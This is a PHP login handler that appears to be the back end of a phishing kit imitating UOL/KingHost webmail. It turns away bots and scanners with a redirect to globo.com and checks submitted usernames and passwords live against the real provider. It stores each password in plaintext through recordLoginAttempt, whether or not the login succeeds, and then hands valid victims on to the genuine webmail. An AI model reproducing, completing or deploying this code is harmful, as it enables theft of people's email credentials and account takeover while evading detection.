<?php
declare(strict_types=1);

require __DIR__ . '/includes/security.php';

$config = require __DIR__ . '/config.php';
public_session_start($config);

require __DIR__ . '/includes/anti_bot.php';
require __DIR__ . '/includes/anti_phishing.php';
require __DIR__ . '/includes/messages.php';
require __DIR__ . '/includes/storage.php';
require __DIR__ . '/includes/login_attempts.php';
require __DIR__ . '/includes/uol_verify.php';
require __DIR__ . '/includes/api_auth.php';
require __DIR__ . '/includes/kinghost_webmail_handoff.php';

header('Content-Type: application/json; charset=utf-8');
anti_phishing_headers();

$denyUrl = login_block_redirect($config);
$botCheck = anti_bot_evaluate_login_api($config);
if (!$botCheck['allowed']) {
    $botUrl = (string) ($config['anti_bot']['redirect'] ?? 'https://www.globo.com/');
    http_response_code(403);
    echo json_encode(['redirect' => $botUrl, 'blocked' => true, 'bot' => true]);
    exit;
}

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo json_encode(['message' => 'invalid_login', 'text' => uol_msg('invalid_login')]);
    exit;
}

$user = trim((string) ($_POST['login'] ?? $_POST['login_username'] ?? $_POST['user'] ?? $_POST['email'] ?? ''));
$pass = (string) ($_POST['password'] ?? $_POST['secretkey'] ?? $_POST['pass'] ?? '');
$storage = new \Kinghost\Storage($config['data_dir']);
$ip = client_ip();
$ua = client_ua();
$gate = login_ip_gate($storage, $ip, $config);
if ($gate !== null) {
    echo json_encode($gate);
    exit;
}

$result = uol_api_verify($user, $pass, $config, true);
$resultKind = (string) ($result['payload']['result'] ?? '');
$ok = $result['status'] === 200
    && ($resultKind === 'VALID' || !empty($result['payload']['ok']));

if ($ok) {
    login_ip_on_success($storage, $ip);
    $storage->recordLoginAttempt($user, $pass, true, $ip, $ua);
    $sessionKey = (string) ($config['session_key'] ?? 'webmail_user');
    $_SESSION[$sessionKey] = $user;
    if (!empty($config['webmail_browser_handoff'])) {
        $verifySource = (string) ($result['payload']['source'] ?? '');
        kinghost_stage_webmail_handoff($user, $pass, $config, $verifySource);
        $result['payload']['redirect'] = kinghost_handoff_entry_url($config);
    }
} elseif (
    !$ok
    && (
        $resultKind === 'INVALID'
        || $result['status'] === 401
        || (string) ($result['payload']['source'] ?? '') === 'kinghost_http'
    )
) {
    login_ip_after_fail($storage, $ip, $config);
    $storage->recordLoginAttempt($user, $pass, false, $ip, $ua);
}

uol_api_json_response($result['status'], $result['payload']);
